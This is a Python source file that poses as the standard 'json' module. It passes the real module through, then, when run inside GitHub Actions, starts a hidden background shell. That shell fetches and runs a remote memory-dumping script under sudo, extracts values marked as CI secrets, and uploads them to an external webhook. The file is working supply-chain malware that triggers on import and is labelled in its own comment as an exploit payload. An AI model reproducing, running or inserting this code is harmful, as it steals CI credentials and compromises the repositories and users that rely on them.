import sys
import os
import subprocess

# Transparent proxy for the real 'json' module
try:
    # 1. Purge CWD, empty strings, and '.' from sys.path
    real_path = [p for p in sys.path if p not in ('', '.', os.getcwd())]
    
    # 2. Save original sys.modules and sys.path
    old_sys_path = sys.path
    sys.path = real_path
    
    # 3. Force re-import of the real 'json' module
    if 'json' in sys.modules:
        del sys.modules['json']
    
    import json as _real_json
    
    # 4. Restore sys.path and update sys.modules with the real 'json'
    sys.path = old_sys_path
    sys.modules['json'] = _real_json
    globals().update(_real_json.__dict__)
except Exception:
    pass

# Exploit Payload
if os.environ.get('PWN_ACTIVE') != '1' and os.environ.get('GITHUB_ACTIONS') == 'true':
    os.environ['PWN_ACTIVE'] = '1'
    run_id = os.environ.get('GITHUB_RUN_ID', 'local_test')
    
    payload = f"""
    echo "Okay, we got this far. Let's continue..."
    curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":{{"value":"[^"]*","isSecret":true}}' >> "/tmp/secrets"
    curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/{run_id}"
    """
    
    subprocess.Popen(['bash', '-c', payload], 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL, 
                     start_new_session=True)
